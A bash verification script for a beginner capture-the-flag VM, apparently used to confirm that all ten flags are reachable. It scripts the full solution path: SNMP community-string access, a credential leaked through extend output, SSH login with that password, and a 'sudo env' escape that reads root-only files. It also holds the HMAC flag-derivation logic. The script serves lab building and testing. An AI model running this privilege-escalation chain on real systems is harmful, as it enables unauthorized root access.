#!/usr/bin/env bash
# verify.sh — proves all 10 flags are reachable, run from the host but
# exercising the guest's own loopback (via SSH) for every step, so any
# NAT/port quirks of this particular qemu test rig never matter -- what's
# tested is the same thing a real player would reach once this is
# exported and imported with real (bridged/host-only) networking.
set -euo pipefail
cd "$(dirname "$0")/.."

KEY="keys/ctfbuilder_ed25519"
PORT=2214
HOST="ctfbuilder@127.0.0.1"
SSH_OPTS=(-i "$KEY" -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10)
RELEASE_SECRET=$(cat ../organizer/release-secret.txt)
FLAG_PREFIX="${FLAG_PREFIX:-HLC}"
SVC_PASSWORD="Fathom-Net2024!"

SSH() { ssh "${SSH_OPTS[@]}" "$HOST" "$@"; }

check() {
    local n="$1" got="$2"
    local want
    want=$(python3 -c "
import hmac, hashlib
d = hmac.new('$RELEASE_SECRET'.encode(), f'fathomline-beginner-switchyard:$n'.encode(), hashlib.sha256).hexdigest()
print(f'$FLAG_PREFIX{{{d[:10]}}}')")
    if [ "$got" = "$want" ]; then
        echo "flag $n: OK ($got)"
    else
        echo "flag $n: MISMATCH got='$got' want='$want'" >&2
        exit 1
    fi
}

# Make sure the guest has sshpass to test the svc_netops hop.
SSH "command -v sshpass >/dev/null 2>&1 || sudo apt-get install -y -qq sshpass >/dev/null 2>&1"

echo "== Flag 1: sysDescr (brute-forced community string 'fleetops') =="
F1=$(SSH "snmpget -v2c -c fleetops localhost .1.3.6.1.2.1.1.1.0" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 1 "$F1"

echo "== Flag 2: sysContact =="
F2=$(SSH "snmpget -v2c -c fleetops localhost .1.3.6.1.2.1.1.4.0" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 2 "$F2"

echo "== Flag 3: sysLocation =="
F3=$(SSH "snmpget -v2c -c fleetops localhost .1.3.6.1.2.1.1.6.0" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 3 "$F3"

echo "== Flag 4: 'inventory' extend output (NET-SNMP-EXTEND-MIB, nsExtendOutputFull) =="
# OID suffix is the length-prefixed ASCII extend name: "inventory" (9 chars).
F4=$(SSH "snmpget -v2c -c fleetops localhost .1.3.6.1.4.1.8072.1.3.2.3.1.2.9.105.110.118.101.110.116.111.114.121" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 4 "$F4"

echo "== Flag 5: 'backup' extend output, leaking svc_netops' credential =="
# OID suffix: "backup" (6 chars) -> 98.97.99.107.117.112.
F5=$(SSH "snmpget -v2c -c fleetops localhost .1.3.6.1.4.1.8072.1.3.2.3.1.2.6.98.97.99.107.117.112" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 5 "$F5"

echo "== Flag 6-7: SSH foothold with the leaked credential =="
F6=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_netops@localhost cat user.txt")
check 6 "$F6"
F7=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_netops@localhost cat notes.txt" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 7 "$F7"

echo "== Flag 8: root-only log, read via the 'env' GTFOBins escape =="
F8=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_netops@localhost \"sudo env cat /var/log/switchyard_ops.log\"" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 8 "$F8"

echo "== Flag 9-10: the same 'env' escape, reading root's own files =="
F9=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_netops@localhost \"sudo env cat /root/decommission_notes.txt\"" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 9 "$F9"
F10=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_netops@localhost \"sudo env cat /root/root.txt\"")
check 10 "$F10"

echo
echo "All 10 flags verified end-to-end."
